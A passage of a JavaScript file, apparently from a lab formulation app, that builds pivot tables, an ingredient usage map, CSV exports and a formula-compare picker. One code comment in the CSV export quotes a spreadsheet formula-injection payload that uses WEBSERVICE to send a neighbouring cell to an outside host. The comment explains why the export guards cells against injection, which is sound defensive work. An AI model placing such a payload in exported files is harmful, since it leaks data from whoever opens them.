  if (typeof filterFormulations === 'function') filterFormulations();
}

// Distinct custom-field names across the scoped formulas (for the Group-by menu).
function _fPivotCustomFieldNames() {
  const names = new Set();
  _faScopedFormulas().forEach(f => (f.customFields || []).forEach(cf => { const n = cf && String(cf.name || '').trim(); if (n) names.add(n); }));
  return [...names].sort((a, b) => a.localeCompare(b));
}
function _computePivot(groupBy, metric) {
  const isCf = groupBy && groupBy.startsWith('cf:');
  const cfName = isCf ? groupBy.slice(3) : null;
  const groups = {};
  _faScopedFormulas().forEach(f => {
    let key;
    if (groupBy === 'project') key = db.projects.find(p => p.id === f.projectId)?.name || '(No Project)';
    else if (isCf) { const cf = (f.customFields || []).find(c => c && c.name === cfName); key = (cf && String(cf.value == null ? '' : cf.value).trim()) || '(none)'; }
    else key = (f[groupBy] || '(none)');
    if (!groups[key]) groups[key] = [];
    groups[key].push(f);
  });

  if (!Object.keys(groups).length)
    return '<div style="color:var(--dk-faint, #94a3b8);padding:30px;text-align:center">' + flMsg('ui.fma.no_pivot_data', null, "No formula data yet.") + '</div>';

  const metricLabels = { count:(globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.object.f90bff8229", { defaultValue: "Formula Count" }) : ('Formula Count')), avg_ing:(globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.object.f22d3376dc", { defaultValue: "Avg Ingredients" }) : ('Avg Ingredients')), avg_steps:(globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.object.9844ece70f", { defaultValue: "Avg Steps" }) : ('Avg Steps')), total_samples:(globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.object.6ff2ec6484", { defaultValue: "Total Samples" }) : ('Total Samples')), total_batches:(globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.object.771863b380", { defaultValue: "Total Batches" }) : ('Total Batches')), avg_cost:(globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.object.cdef590917", { defaultValue: "Avg Cost / kg" }) : ('Avg Cost / kg')) };

  const _formPerKg = f => { try { const c = (typeof computeFormulationCost === 'function') ? computeFormulationCost(f) : null; return (c && isFinite(c.perKg) && !c.nonePriced) ? c.perKg : null; } catch (_) { return null; } };
  const getValue = (forms) => {
    if (metric === 'count')         return forms.length;
    if (metric === 'avg_ing')       return +(forms.reduce((s,f)=>s+(f.composition||[]).length,0)/forms.length).toFixed(1);
    if (metric === 'avg_steps')     return +(forms.reduce((s,f)=>s+(f.steps||[]).length,0)/forms.length).toFixed(1);
    if (metric === 'total_samples') return forms.reduce((s,f)=>s+db.samples.filter(sm=>sm.formulationId===f.id).length,0);
    if (metric === 'total_batches') return forms.reduce((s,f)=>s+_compareBatchCount(f.id),0);
    // null (not 0) when no formula in the group has a cost — so an all-costless
    // group reads as "unknown" (—), not a misleading $0.
    if (metric === 'avg_cost')    { const cs = forms.map(_formPerKg).filter(v=>v!=null); return cs.length ? +(cs.reduce((s,v)=>s+v,0)/cs.length).toFixed(2) : null; }
    return 0;
  };

  const rows = Object.entries(groups)
    .map(([key, forms]) => ({ key, forms, value: getValue(forms) }))
    .sort((a,b) => (b.value==null?-Infinity:b.value) - (a.value==null?-Infinity:a.value));

  const isDecimal = metric.startsWith('avg');
  // Cost metric → currency-format the value cells (in the viewer's display ccy).
  const isCost = metric === 'avg_cost';
  const maxVal = Math.max(...rows.map(r => r.value==null?0:r.value), 1);
  // sumVal drives the Share column (each group's slice of the summed group values).
  const nonNull = rows.filter(r => r.value != null);
  const sumVal  = nonNull.reduce((s,r) => s + r.value, 0);
  // Footer "Total": recompute getValue over EVERY scoped formula at once. For
  // additive metrics that's the plain sum; for the averages (avg_ing/steps/cost)
  // it's the true PER-FORMULA weighted average — not a mean of the per-group
  // means, which would over-weight small groups. (getValue returns null when no
  // formula has a cost, so an all-costless set shows — here too.)
  const allForms = rows.flatMap(r => r.forms);
  const footVal = allForms.length ? getValue(allForms) : null;
  const _ccy = (typeof getDisplayCurrency === 'function') ? getDisplayCurrency() : 'USD';
  const fmtVal = v => isCost ? ((typeof formatMoney === 'function') ? formatMoney(v, _ccy) : ('$' + (+v).toFixed(2))) : (isDecimal ? (+v).toFixed(1) : v);

  const th = (txt, right) => `<th style="padding:8px 12px;background:var(--dk-subtle, #f8fafc);border-bottom:2px solid var(--border);font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px;white-space:nowrap${right?';text-align:right':''}">${txt}</th>`;

  const tableHtml = `<table class="fl-band" style="width:100%;border-collapse:collapse" id="pivot-table-el">
    <thead><tr>
      ${th({ status:flMsg('ui.col.status', null, "Status"), type:flMsg('ui.col.type', null, "Type"), project:flMsg('ui.col.project', null, "Project"), family:flMsg('ui.col.family', null, "Family"), owner:flMsg('ui.col.owner', null, "Owner"), regulatoryCategory:flMsg('ui.fma.reg_category', null, "Regulatory Category"), version:flMsg('ui.col.version', null, "Version") }[groupBy] || (isCf ? cfName : (groupBy.charAt(0).toUpperCase()+groupBy.slice(1))))}
      ${th(metricLabels[metric], true)}
      ${th(flMsg('ui.ppiv.col_share', null, "Share"), true)}
      ${th(flMsg('ui.fma.col_bar', null, "Bar"))}
      ${th(flMsg('ui.col.formulas', null, "Formulas"))}
    </tr></thead>
    <tbody>
      ${rows.map(r => {
        const pct  = Math.round(((r.value==null?0:r.value) / maxVal) * 100);
        const share = (r.value != null && sumVal > 0) ? ((r.value / sumVal) * 100).toFixed(1) + '%' : '—';
        // Clickable group key. Project → its detail page (robust to duplicate
        // names via the group's own formula id; "(No Project)" stays plain).
        // Status / Type → filter the formula list to that group (drill-down like
        // the Batches pivot). Version has no list filter, so it stays plain.
        const projId = groupBy === 'project' ? (r.forms[0] && r.forms[0].projectId) : null;
        let keyCell;
        if (projId) {
          keyCell = `<a style="color:var(--primary);cursor:pointer;font-weight:500" onclick="navigate('project-detail','${projId}')">${esc(r.key)}</a>`;
        } else if ((groupBy === 'status' || groupBy === 'type') && r.key !== '(none)') {
          keyCell = `<a style="color:var(--primary);cursor:pointer;font-weight:500" onclick="_fpDrillDown('${groupBy}',${JSON.stringify(r.key).replace(/"/g,'&quot;')})" title="Filter the formula list to this group">${esc(r.key)}<span style="color:var(--dk-dim, #cbd5e1);margin-left:6px">→</span></a>`;
        } else {
          keyCell = `<span style="font-weight:500">${esc(r.key)}</span>`;
        }
        return `<tr style="border-bottom:1px solid var(--border)">
          <td style="padding:9px 12px">${keyCell}</td>
          <td style="padding:9px 12px;text-align:right;font-weight:700;color:var(--text);font-size:15px">${r.value==null ? '<span style="color:var(--dk-dim, #cbd5e1)">—</span>' : fmtVal(r.value)}</td>
          <td style="padding:9px 12px;text-align:right;color:var(--text-muted);font-size:12px">${share}</td>
          <td style="padding:9px 12px">
            <div style="height:8px;background:var(--dk-raised-2, #e2e8f0);border-radius:2px;overflow:hidden;width:140px">
              <div style="width:${pct}%;height:100%;background:var(--primary);border-radius:0 2px 2px 0"></div>
            </div>
          </td>
          <td style="padding:9px 12px;font-size:12px;color:var(--text-muted)">
            ${r.forms.slice(0,4).map(f=>`<a style="color:var(--primary);cursor:pointer" onclick="navigate('formulation-detail',${fdParams(f.id,'composition')})">${esc(f.name)}</a>`).join(', ')}
            ${r.forms.length > 4 ? flMoreInlineHtml(r.forms.slice(4).map(f=>`, <a style="color:var(--primary);cursor:pointer" onclick="navigate('formulation-detail',${fdParams(f.id,'composition')})">${esc(f.name)}</a>`).join(''), r.forms.length-4) : ''}
          </td>
        </tr>`;
      }).join('')}
    </tbody>
    <tfoot>
      <tr style="background:var(--dk-subtle, #f8fafc);border-top:2px solid var(--border)">
        <td style="padding:8px 12px;font-weight:600">${flMsg('ui.fma.pivot_total', { n: rows.length }, "Total / {{n}} groups")}</td>
        <td style="padding:8px 12px;text-align:right;font-weight:700">${footVal==null ? '<span style="color:var(--dk-dim, #cbd5e1)">—</span>' : fmtVal(footVal)}</td>
        <td colspan="3"></td>
      </tr>
    </tfoot>
  </table>`;
  const isAdditive = ['count', 'total_samples', 'total_batches'].includes(metric);
  const chartHtml = pivotChartHtml(rows, {
    isAdditive, total: isAdditive ? sumVal : null,
    fmt: v => fmtVal(v), title: metricLabels[metric],
    groupBy, useStatusColor: groupBy === 'status',
    open: _fPivotChartOpen, showLabels: _fPivotChartLabels, showValues: _fPivotChartValues, showPct: _fPivotChartPct,
    onToggle: '_togglePivotChart', onOpt: '_setPivotChartOpt',
  });
  return tableHtml + chartHtml;
}

function _togglePivotChart() { _fPivotChartOpen = !_fPivotChartOpen; renderPivotTable(); }
function _setPivotChartOpt(key) {
  if (key === 'labels') _fPivotChartLabels = !_fPivotChartLabels;
  else if (key === 'values') _fPivotChartValues = !_fPivotChartValues;
  else if (key === 'pct') _fPivotChartPct = !_fPivotChartPct;
  renderPivotTable();
}

function exportPivotCSV() {
  const g = document.getElementById('pivot-groupby')?.value || 'status';
  const m = document.getElementById('pivot-metric')?.value  || 'count';
  const table = document.getElementById('pivot-table-el');
  if (!table) return;
  const rows = [...table.querySelectorAll('tr')].map(tr =>
    [...tr.querySelectorAll('th,td')].slice(0,2)
      .map(td => ((typeof csvCell === 'function') ? csvCell : (v => String(v)))(td.textContent.trim()))
      .join(',')
  );
  // UTF-8 BOM so Excel (esp. macOS) reads non-ASCII glyphs correctly; CRLF per RFC 4180.
  const blob = new Blob(['﻿' + rows.join('\r\n')], { type: 'text/csv;charset=utf-8;' });
  const a = document.createElement('a'); a.href = URL.createObjectURL(blob);
  a.download = `formulas-pivot-${g}-${m}.csv`; a.click();
}

// Long-format CSV — one row per (ingredient × formula) usage. Suits
// downstream analytics (pivot tables, R / Python notebooks) better
// than a wide format would, and the source view is already long
// (one ingredient per table row, with its formulas as a comma-list
// blob). Aggregate stats also exported as a short header section.
function exportIngredientMapCSV() {
  // Use the shared csvCell helper — RFC 4180 quoting PLUS the formula-injection
  // guard. Quoting alone does not protect: Excel strips the quotes and then
  // evaluates, so a name of =WEBSERVICE("http://x/?d="&A1) exfiltrates the
  // neighbouring row the moment the file is opened. Fallback mirrors csvCell for
  // the case where utils.js has not loaded.
  const q = (typeof csvCell === 'function') ? csvCell : (v => { let t = String(v == null ? '' : v); if (/^[=+\-@\t\r\n]/.test(t)) t = "'" + t; return /[",\n\r]/.test(t) ? '"' + t.replace(/"/g, '""') + '"' : t; });
  const ingUsage = {};
  // Match the on-screen Ingredient Map scope (Selected vs All).
  _faScopedFormulas().forEach(f => {
    (f.composition || []).forEach(c => {
      if (!c.ingredientId) return;
      if (!ingUsage[c.ingredientId]) ingUsage[c.ingredientId] = [];
      ingUsage[c.ingredientId].push({ formula: f, amount: parseFloat(c.amount), unit: c.unit || 'wt%', role: c.role || '' });
    });
  });
  const lines = [
    ['Ingredient', 'CAS', 'Formula', 'Formula version', 'Amount', 'Unit', 'Role', 'Usage count for ingredient'].map(q).join(',')
  ];
  const sortedIngIds = Object.entries(ingUsage)
    .sort((a, b) => b[1].length - a[1].length)
    .map(([id]) => id);
  sortedIngIds.forEach(ingId => {
    const ing = db.ingredients.find(x => x.id === ingId);
    const ingName = ing ? ing.name : '(unknown)';
    const cas = ing ? (ing.cas || '') : '';
    const uses = ingUsage[ingId];
    uses.forEach(u => {
      lines.push([
        ingName, cas, u.formula.name, u.formula.version || '',
        Number.isFinite(u.amount) ? u.amount : '',
        u.unit, u.role, uses.length,
      ].map(q).join(','));
    });
  });
  // UTF-8 BOM so Excel (esp. macOS) reads non-ASCII glyphs correctly; CRLF per RFC 4180.
  const blob = new Blob(['﻿' + flTakeCsvMark() + lines.join('\r\n')], { type: 'text/csv;charset=utf-8;' });
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = `ingredient-map-${flTodayIso()}.csv`;
  a.click();
  URL.revokeObjectURL(a.href);
}

// Effective wt-% per ingredient for one formula. Built on top of
// _asmIngredientMap() but ALWAYS normalizes to a 100-sum:
//   - For flat formulas, _asmIngredientMap returns raw c.amount
//     sums (no normalization), which means a formula entered as
//     "30 g + 70 g" returns 30/70 and a formula entered as
//     "30 wt% + 70 wt%" also returns 30/70 — visually identical to
//     Abs mode. We normalize here so the % mode is meaningful
//     regardless of which units the user typed.
//   - For formulas with sub-formulas, _asmIngredientMap already
//     gives weights that sum to ~100, so normalizing again is a
//     no-op (idempotent).
// Returns Map<ingredientId, wt%>. Caller decides how to format.
// Compare's Composition rows, largest first (62r; Jun, 17 Nov): by the first formula's effective wt%, then by the most
// any other formula uses, then by name. They used to come in first-seen order. A click on Field still sorts A to Z.
function _faIngBySize(forms, ings) {
  const maps = (forms || []).map(f => { try { return _faEffectiveIngPctMap(f); } catch (_) { return new Map(); } });
  const num = v => { const n = parseFloat(v); return Number.isFinite(n) ? n : 0; };
  const key = new Map(ings.map(i => [i.id, [num(maps[0] && maps[0].get(i.id)), Math.max(0, ...maps.slice(1).map(m => num(m.get(i.id))))]]));
  return ings.slice().sort((a, b) => {
    const ka = key.get(a.id), kb = key.get(b.id);
    return (kb[0] - ka[0]) || (kb[1] - ka[1]) || String(a.name || '').localeCompare(String(b.name || ''), undefined, { sensitivity: 'base' });
  });
}
// A formula whose wt% can't be worked out (mL with no density): its rows still show, as entered (round 12: in wt% the
// whole Composition section was gone, with nothing to say why).
function _faNoPct(f) {
  return _fAnalysisIngValueMode === 'pct' && (f.composition || []).some(c => c && c.ingredientId) && !_faEffectiveIngPctMap(f).size;
}
function _faNoPctNote(forms) {
  const no = forms.filter(_faNoPct);
  return no.length ? ` <span class="fc-sec-note">${no.length === forms.length ? 'As entered' : `${no.map(f => esc(f.name)).join(', ')} as entered`}: no wt% until its mL rows have a density</span>` : '';
}
function _faPctFor(f) { return _fAnalysisIngValueMode === 'pct' && !_faNoPct(f); }
function _faCompareIngIds(forms) {
  const flat = _fAnalysisIngValueMode === 'pct' && typeof _asmIngredientMap === 'function';
  return [...new Set(forms.flatMap(f => flat && !_faNoPct(f) ? [..._asmIngredientMap(f).keys()] : (f.composition || []).map(c => c.ingredientId)))].filter(Boolean);
}
function _faEffectiveIngPctMap(f) {
  if (typeof _asmIngredientMap !== 'function') return new Map();
  const base = _asmIngredientMap(f);
  let total = 0;
  base.forEach(v => { total += (parseFloat(v) || 0); });
  if (!isFinite(total) || total <= 0) return new Map();
  const out = new Map();
  base.forEach((v, id) => {
    const pct = (parseFloat(v) || 0) / total * 100;
    out.set(id, +pct.toFixed(2));
  });
  return out;
}

// ---- Ingredient Map ----
function _ingredientMapHtml() {
  const pctMode = (_fAnalysisIngValueMode === 'pct') && (typeof _asmIngredientMap === 'function');
  // Build ingredient → uses[] differently per mode:
  //   abs: read c.amount + c.unit verbatim from top-level rows
  //   pct: pull effective wt-% from _asmIngredientMap (sub-formula
  //        flattening, so nested-formula leaf ingredients also
  //        appear in this map).
  const ingUsage = {};
  const _scoped = _faScopedFormulas();
  if (pctMode) {
    _scoped.forEach(f => {
      const map = _faEffectiveIngPctMap(f);
      map.forEach((v, ingId) => {
        if (!ingId || v === undefined || v === null) return;
        if (!ingUsage[ingId]) ingUsage[ingId] = [];
        ingUsage[ingId].push({ formula: f, amount: parseFloat(v), unit: 'wt%', role: '' });
      });
    });
  } else {
    _scoped.forEach(f => {
      (f.composition||[]).forEach(c => {
        if (!c.ingredientId) return;
        if (!ingUsage[c.ingredientId]) ingUsage[c.ingredientId] = [];
        ingUsage[c.ingredientId].push({ formula: f, amount: parseFloat(c.amount), unit: c.unit||'wt%', role: c.role||'' });
      });
    });
  }

  const entries = Object.entries(ingUsage).map(([ingId, uses]) => {
    const ing = db.ingredients.find(x => x.id === ingId);
    const nums = uses.map(u=>u.amount).filter(v=>!isNaN(v)&&v>0);
    // Detect mixed units across uses (abs mode only — pct collapses
    // everything to wt% so there's nothing to flag).
    const unitSet = new Set(uses.map(u => u.unit).filter(Boolean));
    return { ing, uses,
      count: uses.length,
      avg:   nums.length ? (nums.reduce((a,b)=>a+b,0)/nums.length).toFixed(2) : null,
      min:   nums.length ? Math.min(...nums).toFixed(2) : null,
      max:   nums.length ? Math.max(...nums).toFixed(2) : null,
      mixedUnits: !pctMode && unitSet.size > 1,
      unitList: [...unitSet],
    };
  }).sort((a,b) => b.count - a.count);

  if (!entries.length)
    return '<div style="color:var(--dk-faint, #94a3b8);padding:30px;text-align:center">' + flMsg('ui.fma.no_ingmap_data', null, "No composition data in formulas yet.") + '</div>';

  const maxCount = Math.max(...entries.map(e=>e.count), 1);
  // `align` matches each header to its body cell's alignment (numeric columns are
  // center/right below); without it the label sits left while the values don't.
  const th = (txt, align) => `<th style="padding:8px 12px;background:var(--dk-subtle, #f8fafc);border-bottom:2px solid var(--border);font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px;white-space:nowrap${align ? `;text-align:${align}` : ''}">${txt}</th>`;
  // Each ingredient's unit cost (cost/kg) in the viewer's display currency.
  const _dispCcy = (typeof getDisplayCurrency === 'function') ? getDisplayCurrency() : 'USD';
  const _ingCostKg = ing => {
    if (!ing || typeof costPerKgInOwnCurrency !== 'function') return '—';
    const own = costPerKgInOwnCurrency(ing.cost, ing.density, ing.densityUnit, ing.unitMass);
    if (own == null) return '—';
    const disp = (typeof convertCurrencySync === 'function') ? convertCurrencySync(own, (ing.cost && ing.cost.currency) || 'USD', _dispCcy) : own;
    return (disp == null) ? '—' : ((typeof formatMoney === 'function') ? formatMoney(disp, _dispCcy) : (+disp).toFixed(2));
  };

  // Toolbar with CSV export — mirrors Pivot tab. Each entry exports
  // its full usage list (which formulas, in what amounts) in long-
  // format so the CSV is downstream-tool-friendly. Also exposes the
  // same Abs / % toggle as the Compare tab so the two views stay in
  // sync (shared state: _fAnalysisIngValueMode).
  const mixedCount = entries.filter(e => e.mixedUnits).length;
  const modeHint = pctMode
    ? `<span style="font-size:11px;color:var(--dk-violet-fg, #7c3aed);font-weight:500" title="% mode: effective weight percent, sub-formulas flattened, one unit.">${flMsg('ui.fma.pct_mode_note', null, "% wt mode — nested ingredients included")}</span>`
    : (mixedCount > 0
      ? `<span style="font-size:11px;color:var(--dk-amber-fg, #b45309);font-weight:500" title="Amounts as entered. With mixed units, Min/Max/Avg do not compare; use % mode."><span class="fl-warn" aria-hidden="true"></span> ${flMsg('ui.fma.mixed_count', { n: mixedCount }, "{{n}} ingredients with mixed units")}</span>`
      : '');
  const toolbarHtml = `
    <div style="padding:10px 18px;border-bottom:1px solid var(--border);display:flex;gap:8px;align-items:center;background:var(--dk-subtle, #f8fafc);flex-wrap:wrap">
      <span style="font-size:11.5px;color:var(--text-muted)">${flMsg('ui.fma.ing_summary', { n: entries.length, m: _scoped.length }, "{{n}} ingredients used across {{m}} formulas")}</span>
      ${modeHint ? `<span style="color:var(--dk-dim, #cbd5e1)">·</span>${modeHint}` : ''}
      <span style="flex:1"></span>
      ${_faScopeToggleHtml()}
      <button class="btn btn-secondary btn-sm${pctMode?' btn-active':''}" onclick="_analysisToggleIngValueMode()" title="Abs: amounts as entered. % wt: effective weight percent, sub-formulas flattened.">${pctMode?'% wt':'∑ Abs'}</button>
    </div>`;

  return toolbarHtml + `<div class="fa-scroll"><table class="fl-band" style="width:100%;border-collapse:collapse" id="ingmap-table-el">
    <thead><tr>
      ${th(flMsg('ui.col.ingredient', null, "Ingredient"))}${th(flMsg('ui.col.formulas', null, "Formulas"),'center')}${th(flMsg('ui.col.usage', null, "Usage"))}${th(flMsg('ui.fma.col_avg_amt', null, "Avg Amount"),'center')}${th(flMsg('ui.ta.foot_min', null, "Min"),'center')}${th(flMsg('ui.ta.foot_max', null, "Max"),'center')}${th(flMsg('ui.col.unit', null, "Unit"))}${(typeof flCostHidden === 'function' && flCostHidden()) ? '' : th(flMsg('ui.col.cost_per_kg', null, "Cost / kg"),'right')}${th(flMsg('ui.col.used_in', null, "Used In"))}
    </tr></thead>
    <tbody>
      ${entries.map(e => {
        const pct = Math.round((e.count/maxCount)*100);
        return `<tr style="border-bottom:1px solid var(--border)">
          <td style="padding:9px 12px;font-weight:500">${e.ing
            ? `<a style="color:var(--primary);cursor:pointer" onclick="navigate('ingredients')">${esc(e.ing.name)}</a>`
            : '<span style="color:var(--dk-faint, #94a3b8)">' + flMsg('ui.rpt.unknown', null, "(unknown)") + '</span>'}</td>
          <td style="padding:9px 12px;text-align:center;font-weight:700;color:var(--primary)">${e.count}</td>
          <td style="padding:9px 12px">
            <div style="height:7px;background:var(--dk-raised-2, #e2e8f0);border-radius:2px;overflow:hidden;width:80px">
              <div style="width:${pct}%;height:100%;background:#93c5fd;border-radius:0 2px 2px 0"></div>
            </div>
          </td>
          <td style="padding:9px 12px;text-align:center;font-size:13px">${e.avg ?? '—'}</td>
          <td style="padding:9px 12px;text-align:center;font-size:13px;color:var(--dk-green-fg, #16a34a);font-weight:500">${e.min ?? '—'}</td>
          <td style="padding:9px 12px;text-align:center;font-size:13px;color:var(--dk-red-fg, #dc2626);font-weight:500">${e.max ?? '—'}</td>
          <td style="padding:9px 12px;font-size:12px;color:var(--text-muted)">${e.mixedUnits ? `<span style="color:var(--dk-amber-fg, #b45309);font-weight:500" title="Used in mixed units (${esc(e.unitList.join(', '))}). Avg/Min/Max do not compare; use % wt.">${esc(e.unitList.join(' / '))} ⚠</span>` : (e.uses[0]?.unit||'—')}</td>
          ${(typeof flCostHidden === 'function' && flCostHidden()) ? '' : `<td style="padding:9px 12px;text-align:right;font-size:13px;white-space:nowrap">${_ingCostKg(e.ing)}</td>`}
          <td style="padding:9px 12px;font-size:12px;color:var(--text-muted);max-width:220px">
            ${e.uses.slice(0,3).map(u=>`<a style="color:var(--primary);cursor:pointer" onclick="navigate('formulation-detail',${fdParams(u.formula.id,'composition')})">${esc(u.formula.name)}</a>`).join(', ')}
            ${e.uses.length>3 ? flMoreInlineHtml(e.uses.slice(3).map(u=>`, <a style="color:var(--primary);cursor:pointer" onclick="navigate('formulation-detail',${fdParams(u.formula.id,'composition')})">${esc(u.formula.name)}</a>`).join(''), e.uses.length-3) : ''}
          </td>
        </tr>`;
      }).join('')}
    </tbody>
  </table></div>`;
}

// ---- Compare ----
// Lineage-aware count helpers. When `_fCompareOriginOnly` is on, both
// helpers skip derived batches (any batch with a parent) and the
// samples that belong to them — answers "how many independent mixing
// events / replicate sets does this formula actually have?" instead
// of "how many process-step rows in the whole tree?"
function _compareBatchCount(formulationId) {
  return db.batches.filter(b => b.formulationId === formulationId
    && (!_fCompareOriginOnly || !b.parentBatchId)).length;
}
function _compareSampleCount(formulationId) {
  if (!_fCompareOriginOnly) {
    return db.samples.filter(s => s.formulationId === formulationId).length;
  }
  const allowedBatchIds = new Set(
    db.batches.filter(b => b.formulationId === formulationId && !b.parentBatchId).map(b => b.id)
  );
  return db.samples.filter(s => s.formulationId === formulationId
    && (!s.batchId || allowedBatchIds.has(s.batchId))).length;
}

// Filter bar + candidate pills for the compare picker. Filters (project /
// status / name-search) narrow the pills so picking from a large library is
// manageable; already-selected formulas are ALWAYS shown (and pinned first)
// so filtering can never hide your current picks.
// The candidate formulas the picker shows, honoring the filters + sort.
// Already-selected formulas are always included and pinned first (so a filter
// never hides your current picks). Shared by the picker HTML + "select all".
function _compareShownFormulas() {
  const q = (_fCompareFltSearch || '').toLowerCase().trim();
  const matches = (f) => {
    if (_fCompareFltProject) {
      if (_fCompareFltProject === '__none__') { if (f.projectId) return false; }
      else if (f.projectId !== _fCompareFltProject) return false;
    }
    if (_fCompareFltStatus && (f.status || '') !== _fCompareFltStatus) return false;
    if (q && !((f.name || '').toLowerCase().includes(q) || (f.uid || '').toLowerCase().includes(q))) return false;
    return true;
  };
  const perKgCache = new Map();
  const perKg = (f) => {
    if (!perKgCache.has(f.id)) {
      let v = null;
      try { const c = (typeof computeFormulationCost === 'function') ? computeFormulationCost(f) : null; if (c && isFinite(c.perKg) && !c.nonePriced) v = c.perKg; } catch (_) {}
      perKgCache.set(f.id, v);
    }
    return perKgCache.get(f.id);
  };
  const cmp = _fCompareFltSort === 'updated'
      ? (a, b) => String(b.updatedAt || '').localeCompare(String(a.updatedAt || ''))
    : _fCompareFltSort === 'cost'
      ? (a, b) => { const pa = perKg(a), pb = perKg(b); return (pa == null ? Infinity : pa) - (pb == null ? Infinity : pb); }
      : (a, b) => (a.name || '').localeCompare(b.name || '');
  const sel = (f) => _fCompareIds.includes(f.id);
  return db.formulations
    .filter(f => sel(f) || matches(f))
    .sort((a, b) => ((sel(a) ? 0 : 1) - (sel(b) ? 0 : 1)) || cmp(a, b));
}

function _compareFilterAndPillsHtml() {
  const q = (_fCompareFltSearch || '').toLowerCase().trim();
  // Status is a lifecycle, so it follows _F_STATUSES rather than the alphabet —
  // same order as the Status chips on the Formulas list.
  const statuses = flEnumOrder([...new Set(db.formulations.map(f => f.status).filter(Boolean))], typeof _F_STATUSES !== 'undefined' ? _F_STATUSES : []);
  const candidates = _compareShownFormulas();
  const anyFilter = !!(_fCompareFltProject || _fCompareFltStatus || q);
  const ctl = 'padding:4px 9px;border:1px solid var(--border);border-radius:10px;font-size:12px;height:28px';

  // "This project" quick-chip: when every selected formula shares one project
  // (and we're not already filtered to it), offer one click to show its siblings.
  const selForms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  const selProjIds = [...new Set(selForms.map(f => f.projectId || '__none__'))];
  const oneProj = (selForms.length && selProjIds.length === 1) ? selProjIds[0] : null;
  const projName = (pid) => pid === '__none__' ? flMsg('ui.dash.sig.no_project', null, "No project") : (db.projects.find(p => p.id === pid)?.name || '—');
  const projChip = (oneProj && _fCompareFltProject !== oneProj)
    ? `<button type="button" class="btn btn-secondary btn-sm" onclick="compareSetFltProject('${oneProj}')" title="Filter candidates to the project your selected formula(s) belong to">⊞ ${flMsg('ui.fma.only_proj', { p: esc(projName(oneProj)) }, "Only {{p}}")}</button>`
    : '';

  // Count of shown candidates that aren't already selected (the bulk-addable set).
  const addable = candidates.filter(f => !_fCompareIds.includes(f.id)).length;
  const canAddMore = addable > 0;
  const selectAllBtn = canAddMore
    ? `<button type="button" class="btn btn-secondary btn-sm" onclick="compareSelectAllShown()" title="Add all shown formulas to the comparison">✓ ${flMsg('ui.fma.sel_all_shown', null, "Select all shown")}</button>`
    : '';

  const filterBar = `
    <div style="padding:8px 18px 4px 18px;display:flex;flex-wrap:wrap;gap:6px;align-items:center">
      <input id="cmp-flt-search" type="text" placeholder="${flMsg('ui.fma.ph_search_cmp', null, "Search name / uid…")}" value="${esc(_fCompareFltSearch)}" oninput="compareSetFltSearch(this.value)" style="${ctl};width:150px" />
      <select onchange="compareSetFltProject(this.value)" style="${ctl};width:auto;min-width:140px;max-width:220px" title="Filter candidates by project">
        <option value="">${flMsg('ui.find.all_projects', null, "All projects")}</option>
        <option value="__none__" ${_fCompareFltProject==='__none__'?'selected':''}>${flMsg('ui.fm.no_project', null, "— No project —")}</option>
        ${flSortByLabel(db.projects, 'name').map(p => `<option value="${p.id}" ${_fCompareFltProject===p.id?'selected':''}>${esc(p.name)}</option>`).join('')}
      </select>
      <select onchange="compareSetFltStatus(this.value)" style="${ctl};width:auto;min-width:120px;max-width:180px" title="Filter candidates by status">
        <option value="">${flMsg('ui.fma.all_statuses', null, "All statuses")}</option>
        ${statuses.map(s => `<option value="${esc(s)}" ${_fCompareFltStatus===s?'selected':''}>${esc(s)}</option>`).join('')}
      </select>
      <select onchange="compareSetFltSort(this.value)" style="${ctl};width:auto" title="Sort the candidate list">
        <option value="name"    ${_fCompareFltSort==='name'?'selected':''}>${flMsg('ui.fma.sort_name', null, "Sort: Name")}</option>
        <option value="updated" ${_fCompareFltSort==='updated'?'selected':''}>${flMsg('ui.fma.sort_newest', null, "Sort: Newest")}</option>
        ${(typeof flCostHidden === 'function' && flCostHidden()) ? '' : `<option value="cost"    ${_fCompareFltSort==='cost'?'selected':''}>${flMsg('ui.fma.sort_cost', null, "Sort: Cost ↑")}</option>`}
      </select>
      ${projChip}
      ${selectAllBtn}
      ${anyFilter ? `<button type="button" class="btn btn-secondary btn-sm" onclick="compareClearFilters()" ><span class="fl-cross" aria-hidden="true" style="width:9px;height:9px;margin-right:4px"></span>${flMsg('ui.common.clear', null, "Clear")}</button>` : ''}
      <span style="font-size:11px;color:var(--dk-faint, #94a3b8);margin-left:auto">${flMsg('ui.fma.showing', { a: candidates.length, b: db.formulations.length }, "Showing {{a}} of {{b}}")}</span>
    </div>`;
  const pills = candidates.length
    ? candidates.map(f => {
        const on = _fCompareIds.includes(f.id);
        return `<label class="cmp-chip${on?' on':''}" title="${esc(f.name)}${f.version?` (v${esc(f.version)})`:''}">
          <input type="checkbox" data-fid="${esc(f.id)}" ${on?'checked':''} onchange="toggleCompareFormula('${f.id}', this)" />
          <span class="cmp-chip-name">${esc(f.name)}</span>${f.version?`<span class="cmp-chip-v">v${esc(f.version)}</span>`:''}
        </label>`;
      }).join('')
    : `<span style="font-size:12px;color:var(--dk-faint, #94a3b8);padding:4px 2px">${flMsg('ui.fma.no_match_filters', null, "No formulas match these filters.")}</span>`;
  return filterBar + `<div style="padding:4px 18px 12px 18px;display:flex;flex-wrap:wrap;gap:5px">${pills}</div>`;
}

function _persistCompareFilters() {
  try {
    localStorage.setItem('formlab_compare_filters', JSON.stringify({
      project: _fCompareFltProject, status: _fCompareFltStatus, sort: _fCompareFltSort,
    }));
  } catch (_) {}
}

// Persist the Compare table's layout (column widths, field-column order,
// header-row height, hidden columns) so a resized / reordered comparison
// survives a reload. Restored on load in formulations.js. Called from every
// layout mutation: column resize, header-row resize, column reorder, column
// show/hide, and the transpose reset.
function _persistCompareLayout() {
